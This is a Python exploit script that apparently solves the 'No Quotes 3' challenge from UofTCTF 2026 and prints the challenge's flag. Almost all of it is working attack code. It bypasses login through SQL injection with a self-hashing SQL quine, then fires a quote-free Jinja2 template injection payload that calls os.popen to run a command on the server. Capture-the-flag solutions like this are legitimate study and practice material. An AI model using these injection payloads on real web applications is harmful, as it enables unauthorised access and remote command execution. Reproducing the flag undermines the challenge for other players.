#!/usr/bin/env python3
"""
No Quotes 3 - UofTCTF 2026 Exploit
Flag: uoftctf{r3cuR510n_7h30R3M_m0M3n7}

Solution: SQL quine with SHA2 + SSTI

The trick is using MySQL's REPLACE/HEX functions to create a self-referential
query, then wrapping it in SHA2() to compute its own hash. This satisfies
the check: sha256(password).hexdigest() == row[1]
"""

import requests
import sys
import re

def solve(target_url):
    # SSTI payload that executes /readflag without quotes or periods
    # Uses lipsum|string to extract characters and ~ for concatenation
    SSTI_PAYLOAD = (
        '{%set p=lipsum|string%}'
        '{%set d=dict|string%}'
        '{%set u=p[18]%}'  # underscore
        '{%set ar=p[15]~p[14]~p[10]~p[27]%}'  # args
        '{%set it=p[6]~p[5]~p[11]~p[23]~p[27]%}'  # items
        '{%set ritems=(request|attr(ar)|attr(it)()|list)%}'
        '{%set b=ritems[0][0]%}'  # 'b' from request.args
        '{%set gl=u~u~p[10]~p[19]~p[7]~b~p[15]~p[19]~p[27]~u~u%}'  # __globals__
        '{%set gi=u~u~p[10]~p[11]~p[5]~p[6]~p[5]~p[11]~p[23]~u~u%}'  # __getitem__
        '{%set os=p[7]~p[27]%}'  # os
        '{%set fi=u~u~p[1]~p[6]~p[19]~p[11]~u~u%}'  # __file__
        '{%set po=p[26]~p[7]~p[26]~p[11]~p[3]%}'  # popen
        '{%set re=p[14]~p[11]~p[15]~d[8]%}'  # read
        '{%set rf=p[14]~p[11]~p[15]~d[8]~p[1]~p[19]~p[15]~p[10]%}'  # readflag
        '{%set sl=(lipsum|attr(gl)|attr(gi)(os)|attr(fi))[0]%}'  # / from os.__file__
        '{%set cmd=sl~rf%}'  # /readflag
        '{{lipsum|attr(gl)|attr(gi)(os)|attr(po)(cmd)|attr(re)()}}'
    )

    # Username must end with backslash for SQL escape trick
    username = SSTI_PAYLOAD + '\\'
    username_hex = username.encode().hex().upper()

    # SQL quine template with SHA2
    # The # placeholder (0x23) gets replaced with the hex of the entire template
    # REPLACE(0xDATA, 0x23, HEX(0xDATA)) reconstructs the password
    # SHA2(..., 256) computes the hash, matching Python's sha256
    S = f") UNION SELECT 0x{username_hex}, SHA2(REPLACE(0x#, 0x23, HEX(0x#)), 256)-- -"

    # Hex encode the template
    DATA = S.encode().hex().upper()

    # Build final password by replacing placeholder with hex data
    password = S.replace("#", DATA)

    print(f"[*] Target: {target_url}")
    print(f"[*] Username length: {len(username)}")
    print(f"[*] Password length: {len(password)}")

    # Send exploit
    session = requests.Session()

    print("[*] Sending login request...")
    response = session.post(
        f"{target_url}/login",
        data={"username": username, "password": password},
        allow_redirects=False
    )

    if response.status_code != 302:
        print(f"[-] Login failed: {response.status_code}")
        print(response.text[:500])
        return None

    print("[+] Login successful!")

    # Visit /home?b=1 to trigger SSTI
    # The b=1 parameter provides 'b' character for the payload
    print("[*] Triggering SSTI at /home?b=1...")
    home_response = session.get(f"{target_url}/home?b=1")

    # Extract flag
    flag_match = re.search(r'uoftctf\{[^}]+\}', home_response.text)
    if flag_match:
        flag = flag_match.group()
        print(f"\n[+] FLAG: {flag}\n")
        return flag
    else:
        print("[-] Flag not found in response")
        print(home_response.text[:1000])
        return None

if __name__ == "__main__":
    if len(sys.argv) > 1:
        url = sys.argv[1]
    else:
        url = "https://no-quotes-3-ee6969ca0bfbd43a.chals.uoftctf.org"

    if not url.startswith("http"):
        url = f"https://{url}"

    solve(url)
